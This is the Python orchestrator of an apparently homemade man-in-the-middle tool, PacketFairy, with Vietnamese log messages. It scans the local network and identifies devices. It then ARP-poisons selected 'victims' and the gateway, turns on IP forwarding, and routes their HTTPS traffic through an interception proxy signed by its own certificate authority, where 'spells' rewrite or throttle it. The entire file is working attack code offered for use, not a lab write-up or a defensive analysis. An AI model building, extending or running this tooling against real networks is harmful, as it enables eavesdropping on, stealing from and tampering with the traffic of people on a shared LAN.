# Copyright (c) Thanh Duy-Steve Author (@thanhduykx) - original contributions. https://github.com/thanhduykx
"""PacketFairy orchestrator: ties ARP spoofing, forwarding and the interceptor together."""
from __future__ import annotations

import ipaddress
import logging
import socket
import threading
from collections import deque

from scapy.all import conf

from packetfairy.engine.arp_manager import ArpSpoofer, discover
from packetfairy.engine.cert_authority import CertAuthority
from packetfairy.engine.forwarder import disable_forwarding, enable_forwarding, is_running_as_admin
from packetfairy.engine.https_proxy import HttpsMitmProxy
from packetfairy.engine.interceptor import Interceptor
from packetfairy.engine.models import Device, Spells

logger = logging.getLogger(__name__)


class PacketFairy:
    def __init__(self) -> None:
        self._lock = threading.RLock()
        self._devices: dict[str, Device] = {}
        self._targets: dict[str, Device] = {}  # victims with spells applied
        self._log: deque[str] = deque(maxlen=200)
        self._running = False
        self._scanning = False
        self._identified: set[str] = set()
        self._forwarded_ifaces: list[str] = []

        self.interface = str(conf.iface)
        route = conf.route.route("0.0.0.0/0")  # (iface, our_ip, gateway_ip)
        self.our_ip = route[1]
        self.gateway_ip = route[2]
        from scapy.all import get_if_hwaddr

        self.our_mac = get_if_hwaddr(self.interface)

        self.spoofer = ArpSpoofer(self.our_mac, self.gateway_ip, self.interface)
        self.interceptor = Interceptor(self)
        self.ca = CertAuthority()
        self.https_proxy_port = 8443
        self.https_proxy = HttpsMitmProxy(
            self,
            ca=self.ca,
            port=self.https_proxy_port,
            orig_dst_lookup=self._lookup_https_orig_dst,
        )

        self.log(f"PacketFairy len tren {self.interface} (we={self.our_ip}, gw={self.gateway_ip})")
        if not is_running_as_admin():
            self.log("CANH BAO: chua chay voi quyen Admin — MITM se khong hoat dong!")

    def _lookup_https_orig_dst(self, peer_ip: str, peer_port: int) -> tuple[str, int] | None:
        with self.interceptor._nat_lock:
            return self.interceptor.https_nat.get((peer_ip, peer_port))

    def ca_cert_pem(self) -> bytes:
        return self.ca.ca_cert_pem()

    # ------------------------------------------------------------------ log
    def log(self, message: str) -> None:
        logger.info(message)
        self._log.append(message)

    # ------------------------------------------------------------- discovery
    def scan(self) -> list[dict]:
        """ARP-sweep the local /24 and refresh the device table."""
        with self._lock:
            if self._scanning:
                return []
            self._scanning = True
        try:
            cidr = str(ipaddress.ip_network(f"{self.our_ip}/24", strict=False))
            self.log(f"Quet LAN {cidr} ...")
            found = discover(cidr, self.interface)
            with self._lock:
                for entry in found:
                    ip = entry["ip"]
                    if ip == self.our_ip:
                        continue  # our own NIC answers its own ARP sweep — skip self
                    device = self._devices.get(ip)
                    if device is None:
                        device = Device(ip=ip, mac=entry["mac"])
                        self._devices[ip] = device
                        self._identified.discard(ip)
                    else:
                        if device.mac != entry["mac"]:
                            device.mac = entry["mac"]
                            self._identified.discard(ip)  # MAC changed (randomized): identify again
                    if ip == self.gateway_ip:
                        device.is_gateway = True
                # Identify unknown devices (hostname + vendor) concurrently — best effort.
                pending = [
                    (d.ip, d.mac) for d in self._devices.values() if d.ip not in self._identified
                ]

            if pending:
                from concurrent.futures import ThreadPoolExecutor

                from packetfairy.engine.identify import identify

                def do_identify(item):
                    ip, mac = item
                    try:
                        return ip, mac, identify(ip, mac)
                    except Exception:
                        return ip, mac, {"hostname": "", "vendor": ""}

                with ThreadPoolExecutor(max_workers=min(12, len(pending))) as pool:
                    for ip, mac, info in pool.map(do_identify, pending):
                        with self._lock:
                            device = self._devices.get(ip)
                            if device is None or device.mac != mac:
                                continue  # stale result
                            device.hostname = info["hostname"]
                            device.vendor = info["vendor"]
                            self._identified.add(ip)
                        label = info["hostname"] or info["vendor"] or "khong ro"
                        self.log(f"🔎 Nhan dien {ip}: {label}")

            with self._lock:
                kept = len(self._devices)
                devices = [d.as_dict() for d in self._devices.values()]
            self.log(f"Quet xong: {kept} thiet bi (da loai may minh)")
            return devices
        finally:
            with self._lock:
                self._scanning = False

    # --------------------------------------------------------------- spells
    def set_spells(self, ip: str, spells_data: dict) -> None:
        ip = ip.strip()
        try:
            ipaddress.ip_address(ip)
        except ValueError as exc:
            raise ValueError(f"Invalid IP: {ip}") from exc

        spells = Spells.from_dict(spells_data)
        with self._lock:
            device = self._devices.get(ip)
            if device is None:
                # Accept unseen targets; resolve MAC on the spot.
                from packetfairy.engine.arp_manager import resolve_mac

                mac = resolve_mac(ip, self.interface) or ""
                device = Device(ip=ip, mac=mac)
                self._devices[ip] = device
                if not mac:
                    self.log(f"CANH BAO: khong lay duoc MAC cua {ip} — chi throttle ap dung duoc")
            device.spells = spells

            if spells == Spells() :
                self._targets.pop(ip, None)
            else:
                self._targets[ip] = device

            need_run = bool(self._targets)
        self.log(f"Phep cho {ip}: {spells.as_dict()}")

        if need_run and not self._running:
            self.start()
        elif not need_run and self._running:
            self.stop()
        elif self._running:
            # Refresh spoof targets + throttle rates live.
            self.spoofer.set_targets({t.ip: t.mac for t in self._targets.values() if t.mac})

    # ---------------------------------------------------------------- state
    def target_ips(self) -> set[str]:
        with self._lock:
            return {ip for ip, d in self._targets.items() if d.spells != Spells()}

    def get_target(self, ip: str) -> Device | None:
        with self._lock:
            device = self._targets.get(ip)
            if device is None:
                return None
            # Return a lightweight copy so the interceptor never races the web UI.
            return Device(ip=device.ip, mac=device.mac, spells=Spells.from_dict(device.spells.as_dict()))

    def state(self) -> dict:
        with self._lock:
            return {
                "admin": is_running_as_admin(),
                "running": self._running,
                "scanning": self._scanning,
                "our_ip": self.our_ip,
                "our_mac": self.our_mac,
                "gateway_ip": self.gateway_ip,
                "interface": self.interface,
                "https_proxy_port": self.https_proxy.bound_port,
                "devices": sorted(
                    (d.as_dict() for d in self._devices.values()), key=lambda d: d["ip"]
                ),
                "stats": {
                    "seen": self.interceptor.stats["seen"],
                    "per_victim": dict(self.interceptor.stats["per_victim"]),
                    "rewrites": self.interceptor.stats["rewrites"],
                    "https_rewrites": self.https_proxy.stats["https_rewrites"],
                },
                "log": list(self._log)[-60:],
            }

    # ----------------------------------------------------------- lifecycle
    def start(self) -> None:
        with self._lock:
            if self._running:
                return
            self._running = True
        try:
            self._forwarded_ifaces = enable_forwarding()
            # Prefer a MAC we already learned during the LAN scan before ARP'ing again.
            if self.spoofer.gateway_mac is None:
                gw = self._devices.get(self.gateway_ip)
                if gw is not None and gw.mac:
                    self.spoofer.gateway_mac = gw.mac
            self.spoofer.set_targets({t.ip: t.mac for t in self._targets.values() if t.mac})
            self.spoofer.start()
            self.https_proxy.start()
            self.https_proxy_port = self.https_proxy.bound_port
            self.interceptor.start()
            self.log(f"MITM bat dau: ARP poison + Forward + HTTPS proxy :{self.https_proxy_port}")
        except Exception as exc:
            self._running = False
            logger.exception("start failed")
            self.log(f"Khong start duoc: {exc}")
            raise

    def stop(self) -> None:
        with self._lock:
            if not self._running:
                return
            self._running = False
        try:
            self.interceptor.stop()
        finally:
            try:
                self.https_proxy.stop()
            finally:
                try:
                    self.spoofer.stop()
                finally:
                    if self._forwarded_ifaces:
                        indices = [int(name.split(":", 1)[0]) for name in self._forwarded_ifaces]
                        disable_forwarding(indices)
                        self._forwarded_ifaces = []
        self.log("MITM dung: ARP da phuc hoi")

    def shutdown(self) -> None:
        try:
            self.stop()
        except Exception:
            logger.exception("shutdown error")
